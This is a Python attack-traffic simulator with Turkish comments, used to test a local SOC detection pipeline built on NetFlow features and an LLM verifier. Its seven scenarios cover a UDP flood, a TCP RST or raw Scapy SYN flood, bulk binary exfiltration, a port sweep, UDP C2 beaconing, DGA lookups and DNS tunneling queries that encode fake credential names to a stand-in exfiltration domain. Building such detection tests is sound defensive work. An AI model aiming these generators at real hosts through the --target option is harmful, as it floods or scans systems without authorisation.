#!/usr/bin/env python3
"""
scripts/netflow_attack_test.py

Saf NetFlow (L3/L4) saldırı simülatörü: HTTP veya uygulama katmanı (Layer 2) payload'u
OLMADAN yalnızca paket sayısı, bayt asimetrisi, TCP bayrakları (SYN/RST), port dağılımı
ve paket hızı üzerinden Layer 1 (XGBoost NetFlow) + telemetri + kör LLM doğrulayıcıyı test eder.

Port aralıkları `core/live_soc.py` içindeki `SIMULATED_ATTACKER_RANGES` ile eşleşir:
 15) UDP Volumetric Flood               [195.54.160.149] -> impact (high_packet_rate)
 16) TCP RST / SYN Connection Flood     [185.156.73.54]  -> impact (syn/rst + burst)
 17) Asymmetric Raw Binary Exfiltration [45.95.147.226]  -> exfil  (>1 MB binary upload)
 18) Zero-Payload Stealth Port Sweep    [89.248.165.184] -> recon  (20 ports, 0B payload)
 19) Periodic Raw UDP C2 Beaconing      [109.206.240.15] -> c2     (16 periodic UDP beacons)

Kullanım:
  .venv/bin/python3 scripts/netflow_attack_test.py              # Tüm 5 NetFlow senaryosu
  .venv/bin/python3 scripts/netflow_attack_test.py 15 17 18     # Sadece seçilenler
  .venv/bin/python3 scripts/netflow_attack_test.py --list       # Senaryoları listele
  sudo .venv/bin/python3 scripts/netflow_attack_test.py 16 --raw # Ham Scapy SYN flood
"""

import argparse
import contextlib
import os
import random
import socket
import struct
import threading
import time

TARGET_HOST = "127.0.0.1"
TCP_SINK_PORT = 9998   # HTTP_EXTRA_PORTS dışında saf L4 TCP hedefi
UDP_SINK_PORT = 9999   # LOCAL_NOISE_UDP_PORTS dışında saf L4 UDP hedefi

SCENARIO_PORT_RANGES = {
    15: (48000, 48299, "195.54.160.149"),
    16: (48300, 48599, "185.156.73.54"),
    17: (48600, 48899, "45.95.147.226"),
    18: (48900, 49199, "89.248.165.184"),
    19: (49200, 49499, "109.206.240.15"),
    20: (49500, 49799, "185.234.217.91"),
    21: (49800, 50099, "91.215.85.140"),
}
DNS_SINK_PORT = 5354

_port_cursors = {
    sid: random.randint(lo, hi - 50)
    for sid, (lo, hi, _) in SCENARIO_PORT_RANGES.items()
}


def _next_port(scenario_id: int) -> int:
    lo, hi, _ = SCENARIO_PORT_RANGES[scenario_id]
    cur = _port_cursors[scenario_id]
    nxt = cur + 1
    if nxt >= hi:
        nxt = lo
    _port_cursors[scenario_id] = nxt
    return cur


@contextlib.contextmanager
def _raw_tcp_sink(port: int):
    """HTTP olmayan ham TCP verisini kabul eden ve 0 byte dönen geçici alıcı."""
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", port))
    srv.listen(64)
    srv.settimeout(0.2)
    stop = threading.Event()

    def _handle(conn: socket.socket):
        with conn:
            conn.settimeout(1.5)
            try:
                while not stop.is_set():
                    chunk = conn.recv(65536)
                    if not chunk:
                        break
            except OSError:
                pass

    def _loop():
        while not stop.is_set():
            try:
                conn, _ = srv.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            threading.Thread(target=_handle, args=(conn,), daemon=True).start()

    t = threading.Thread(target=_loop, daemon=True)
    t.start()
    try:
        yield port
    finally:
        stop.set()
        try:
            srv.close()
        except OSError:
            pass
        t.join(timeout=1.0)


@contextlib.contextmanager
def _raw_udp_sink(port: int, echo: bool = False):
    """Saf UDP alıcısı (echo=True ise C2 beacon yanıtı için küçük ACK döner)."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind(("127.0.0.1", port))
    sock.settimeout(0.2)
    stop = threading.Event()

    def _loop():
        while not stop.is_set():
            try:
                _, addr = sock.recvfrom(4096)
                if echo:
                    sock.sendto(b"\x01\x00\x00\x00", addr)
            except socket.timeout:
                continue
            except OSError:
                break

    t = threading.Thread(target=_loop, daemon=True)
    t.start()
    try:
        yield port
    finally:
        stop.set()
        try:
            sock.close()
        except OSError:
            pass
        t.join(timeout=1.0)


def _bind_udp_source(scenario_id: int) -> socket.socket:
    for _ in range(100):
        sport = _next_port(scenario_id)
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            sock.bind(("127.0.0.1", sport))
            return sock
        except OSError:
            sock.close()
    raise RuntimeError(f"Senaryo {scenario_id} için UDP kaynak portu bulunamadı")


# ==========================================================
# SAF NETFLOW SENARYOLARI (15-19)
# ==========================================================

def scenario_15_udp_flood(target_host: str = TARGET_HOST, **_):
    ip = SCENARIO_PORT_RANGES[15][2]
    count = 150
    payload = b"\xde\xad\xbe\xef" * 16  # 64B saf ikili dolgu (HTTP yok)
    print(f"\n[Senaryo 15] UDP Volumetric Flood ({count} pkt) | Saldırgan IP: {ip}")
    print(f"  -> Hedef : {target_host}:{UDP_SINK_PORT} (UDP, 0 HTTP payload)")
    with _raw_udp_sink(UDP_SINK_PORT, echo=False):
        sock = _bind_udp_source(15)
        try:
            for _ in range(count):
                sock.sendto(payload, (target_host, UDP_SINK_PORT))
        finally:
            sock.close()
    print("  -> Beklenen: Layer-1 DoS/Fuzzers veya NetFlow high_packet_rate + LLM doğrulama")


def scenario_16_tcp_conn_flood(target_host: str = TARGET_HOST, use_raw: bool = False, **_):
    ip = SCENARIO_PORT_RANGES[16][2]
    if use_raw:
        if os.geteuid() != 0:
            print("\n[Senaryo 16] --raw bayrağı root/sudo gerektirir; standart L4 RST flood'a geçiliyor.")
        else:
            try:
                from scapy.all import IP, TCP, send  # type: ignore

                sport = _next_port(16)
                print(f"\n[Senaryo 16] Raw TCP SYN Flood (35 SYN, ACK=0) | Saldırgan IP: {ip}")
                pkts = [
                    IP(dst=target_host) / TCP(sport=sport, dport=TCP_SINK_PORT, flags="S", seq=1000 + i)
                    for i in range(35)
                ]
                send(pkts, verbose=False)
                print("  -> Beklenen: NetFlow syn_without_handshake + Layer-1 SYN Flood analizi")
                return
            except Exception as exc:
                print(f"  [!] Scapy raw gönderim başarısız ({exc}); standart L4 RST flood'a geçiliyor.")

    burst = 18
    print(f"\n[Senaryo 16] TCP RST / Connection Flood ({burst} yarı-kesilmiş bağlantı) | Saldırgan IP: {ip}")
    print(f"  -> Hedef : {target_host}:{TCP_SINK_PORT} (0B payload, SO_LINGER RST)")
    with _raw_tcp_sink(TCP_SINK_PORT):
        for _ in range(burst):
            sport = _next_port(16)
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            # Kapanışta FIN yerine anında RST gönder (anomali bayrağı)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
            try:
                s.bind(("127.0.0.1", sport))
                s.connect((target_host, TCP_SINK_PORT))
            except OSError:
                pass
            finally:
                s.close()
            time.sleep(0.02)
    print("  -> Beklenen: non_http_connection_burst / reset_heavy + LLM doğrulama")


def scenario_17_binary_exfiltration(target_host: str = TARGET_HOST, **_):
    ip = SCENARIO_PORT_RANGES[17][2]
    total_bytes = 1_150_000  # > TELEMETRY_EXFIL_MIN_BYTES (1_000_000)
    chunk = b"\xaa\x55\x00\xff" * 4096  # 16 KB opak ikili blok (HTTP yok)
    print(f"\n[Senaryo 17] Asymmetric Raw Binary TCP Exfiltration (~1.15 MB) | Saldırgan IP: {ip}")
    print(f"  -> Hedef : {target_host}:{TCP_SINK_PORT} (Saf ikili akış, 0B HTTP)")
    with _raw_tcp_sink(TCP_SINK_PORT):
        sport = _next_port(17)
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(3.0)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sent = 0
        try:
            s.bind(("127.0.0.1", sport))
            s.connect((target_host, TCP_SINK_PORT))
            while sent < total_bytes:
                s.sendall(chunk)
                sent += len(chunk)
        except OSError as exc:
            print(f"  [!] Akış hatası: {exc}")
        finally:
            s.close()
    print(f"  -> Gönderilen: {sent:,} byte (0B uygulama yanıtı) | Beklenen: netflow_asymmetric_upload / Theft")


def scenario_18_stealth_port_sweep(target_host: str = TARGET_HOST, **_):
    ip = SCENARIO_PORT_RANGES[18][2]
    scan_ports = [
        21, 22, 23, 25, 80, 110, 135, 139, 143, 443,
        445, 993, 1433, 3306, 3389, 5432, 5900, 6379, 8080, 9200,
    ]
    print(f"\n[Senaryo 18] Zero-Payload Stealth Multi-Port TCP Sweep ({len(scan_ports)} port) | Saldırgan IP: {ip}")
    print("  -> 0 byte uygulama payload'u (yalnızca L4 SYN/RST taraması)")
    for dport in scan_ports:
        for _ in range(5):
            sport = _next_port(18)
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.15)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
            try:
                s.bind(("127.0.0.1", sport))
                s.connect_ex((target_host, dport))
                break
            except OSError:
                continue
            finally:
                s.close()
    print("  -> Beklenen: multi_port_service_scan + Layer-1 Reconnaissance + LLM doğrulama")


def scenario_19_udp_c2_beaconing(target_host: str = TARGET_HOST, **_):
    ip = SCENARIO_PORT_RANGES[19][2]
    beacons = 16
    beacon_pkt = b"\xbe\xac\x00\x01" + (b"\x42" * 60)  # 64B sabit boyutlu C2 kalp atışı
    print(f"\n[Senaryo 19] Periodic Raw UDP C2 Beaconing ({beacons}x 64B) | Saldırgan IP: {ip}")
    print(f"  -> Hedef : {target_host}:{UDP_SINK_PORT} (çift yönlü saf UDP akışları)")
    replies = 0
    with _raw_udp_sink(UDP_SINK_PORT, echo=True):
        for _ in range(beacons):
            sock = _bind_udp_source(19)
            sock.settimeout(0.3)
            try:
                sock.sendto(beacon_pkt, (target_host, UDP_SINK_PORT))
                try:
                    sock.recvfrom(256)
                    replies += 1
                except socket.timeout:
                    pass
            finally:
                sock.close()
            time.sleep(0.12)
    print(f"  -> Yanıtlanan beacon: {replies}/{beacons} | Beklenen: non_http_connection_burst + LLM doğrulama")


def _build_dns_query(fqdn: str, qtype: int = 1, txid: int = 0x1234) -> bytes:
    q = b"".join(bytes([len(p)]) + p.encode() for p in fqdn.strip(".").split(".")) + b"\x00"
    return struct.pack(">HHHHHH", txid, 0x0100, 1, 0, 0, 0) + q + struct.pack(">HH", qtype, 1)


@contextlib.contextmanager
def _raw_dns_sink(port: int, nxdomain: bool = False):
    """Minimal UDP DNS responder (NXDOMAIN or empty NOERROR) so Zeek logs full dns.log rows."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind(("127.0.0.1", port))
    sock.settimeout(0.2)
    stop = threading.Event()

    def _loop():
        while not stop.is_set():
            try:
                data, addr = sock.recvfrom(4096)
            except socket.timeout:
                continue
            except OSError:
                break
            if len(data) < 12:
                continue
            flags = 0x8183 if nxdomain else 0x8180
            resp = data[:2] + struct.pack(">H", flags) + struct.pack(">HHHH", 1, 0, 0, 0) + data[12:]
            try:
                sock.sendto(resp, addr)
            except OSError:
                break

    t = threading.Thread(target=_loop, daemon=True)
    t.start()
    try:
        yield port
    finally:
        stop.set()
        try:
            sock.close()
        except OSError:
            pass
        t.join(timeout=1.0)


def _send_dns_queries(scenario_id: int, queries, qtype: int, nxdomain: bool, target_host: str):
    answered = 0
    with _raw_dns_sink(DNS_SINK_PORT, nxdomain=nxdomain):
        for i, fqdn in enumerate(queries):
            sock = _bind_udp_source(scenario_id)
            sock.settimeout(0.4)
            try:
                sock.sendto(_build_dns_query(fqdn, qtype, 0x2000 + i), (target_host, DNS_SINK_PORT))
                try:
                    sock.recvfrom(512)
                    answered += 1
                except socket.timeout:
                    pass
            finally:
                sock.close()
            time.sleep(0.1)
    return answered


def scenario_20_dns_dga_burst(target_host: str = TARGET_HOST, **_):
    ip = SCENARIO_PORT_RANGES[20][2]
    queries = [
        "x7q9m2k4v8p1w3z6r5.biz", "k9v2n8q4m7x1z5p3w6.ru", "m4p9x2k7q1v8n6z3t5.info",
        "qz8w3x7v1k5m9p2n4r.top", "v3k8q1z7x5m2p9w4n6.xyz", "p7x2m9k4q8v1z6w3n5.cc",
        "zx4k9q2m7p1v8w5n3r.biz", "w8n3v7k1q5x9m2p4z6.ru", "n2m8k4x9q1v7p3w5z6.info",
        "r5z1w9v3k7q2x8m4p6.top", "t6p2q8x4m1k9v5w3z7.xyz", "k1v7x3q9m5p2w8z4n6.cc",
    ]
    print(f"\n[Senaryo 20] DNS DGA Botnet Burst ({len(queries)} NXDOMAIN) | Saldırgan IP: {ip}")
    n = _send_dns_queries(20, queries, 1, True, target_host)
    print(f"  -> Yanıtlanan: {n}/{len(queries)} | Beklenen: DnsWorker DGA_Botnet -> C2_Beaconing / T1568.002")


def scenario_21_dns_tunneling_exfil(target_host: str = TARGET_HOST, **_):
    ip = SCENARIO_PORT_RANGES[21][2]
    queries = [
        "4a6f686e446f6553656372657450617373776f726444756d70.9f8e7d6c5b4a3210fedcba98.c2-tunnel-exfil.net",
        "6d61696c7365727665722d61646d696e2d63726564656e7469616c73.a1b2c3d4e5f60718293a4b5c.c2-tunnel-exfil.net",
        "637573746f6d65725f64625f64756d705f636861726765645f7061796c6f6164.0f1e2d3c4b5a69788796a5b4.c2-tunnel-exfil.net",
        "73736e5f6c6973745f6578706f72745f6261746368303031.deadbeefcafebabe0123456789ab.c2-tunnel-exfil.net",
        "6170695f6b65795f736b5f6c6976655f3534333231.5a4b3c2d1e0f9a8b7c6d5e4f3a2b.c2-tunnel-exfil.net",
        "68725f73616c6172795f737072656164736865657430.b7a69584736251403f2e1d0c9b8a.c2-tunnel-exfil.net",
    ]
    print(f"\n[Senaryo 21] DNS Tunneling Exfiltration ({len(queries)} TXT) | Saldırgan IP: {ip}")
    n = _send_dns_queries(21, queries, 16, False, target_host)
    print(f"  -> Yanıtlanan: {n}/{len(queries)} | Beklenen: DnsWorker DNS_Tunneling_Exfil -> Exfiltration / T1048.003")


SCENARIOS = {
    15: ("UDP Volumetric Flood (Zero-Payload)", "impact", scenario_15_udp_flood),
    16: ("TCP RST / SYN Connection Flood", "impact", scenario_16_tcp_conn_flood),
    17: ("Asymmetric Binary Exfiltration", "exfil", scenario_17_binary_exfiltration),
    18: ("Zero-Payload Stealth Port Sweep", "recon", scenario_18_stealth_port_sweep),
    19: ("Periodic Raw UDP C2 Beaconing", "c2", scenario_19_udp_c2_beaconing),
    20: ("DNS DGA Botnet Burst", "dns", scenario_20_dns_dga_burst),
    21: ("DNS Tunneling Exfiltration", "dns", scenario_21_dns_tunneling_exfil),
}


def main():
    parser = argparse.ArgumentParser(
        description="MITRE SOC Saf NetFlow (L3/L4) Saldırı Simülatörü (Senaryo 15-19)"
    )
    parser.add_argument("scenarios", nargs="*", type=int, help="Çalıştırılacak senaryo numaraları (örn: 15 17)")
    parser.add_argument("--list", action="store_true", help="Mevcut NetFlow senaryolarını listeler")
    parser.add_argument("--category", choices=["impact", "exfil", "recon", "c2", "dns"], help="Kategoriye göre çalıştır")
    parser.add_argument("--random", type=int, metavar="N", help="Rastgele N senaryo seç")
    parser.add_argument("--target", default=TARGET_HOST, help="Hedef IP (varsayılan 127.0.0.1)")
    parser.add_argument("--raw", action="store_true", help="Senaryo 16 için sudo Scapy ham SYN flood dener")
    args = parser.parse_args()

    if args.list:
        print("Kullanılabilir Saf NetFlow Senaryoları (5 Adet):")
        for sid, (title, cat, _) in SCENARIOS.items():
            ip = SCENARIO_PORT_RANGES[sid][2]
            print(f"  {sid:>2}) [{cat:<6}] {title:<38} (Saldırgan IP: {ip})")
        return

    if args.scenarios:
        selected = [s for s in args.scenarios if s in SCENARIOS]
    elif args.category:
        selected = [sid for sid, (_, cat, _) in SCENARIOS.items() if cat == args.category]
    elif args.random:
        k = max(1, min(args.random, len(SCENARIOS)))
        selected = random.sample(list(SCENARIOS.keys()), k)
    else:
        selected = list(SCENARIOS.keys())

    print("=== MITRE SOC Saf NetFlow (L3/L4) Saldırı Simülatörü ===")
    print(f"Hedef          : {args.target} (TCP:{TCP_SINK_PORT}, UDP:{UDP_SINK_PORT})")
    print(f"Seçilenler     : {selected}")

    for idx, sid in enumerate(selected):
        _, _, fn = SCENARIOS[sid]
        fn(target_host=args.target, use_raw=args.raw)
        if idx + 1 < len(selected):
            time.sleep(0.8)

    print(
        "\n[+] Tüm NetFlow senaryoları gönderildi! "
        "~10-12 sn (flow timeout) içinde live_soc.py çıktısında Layer 1 ve telemetri sonuçlarını görebilirsin."
    )


if __name__ == "__main__":
    main()
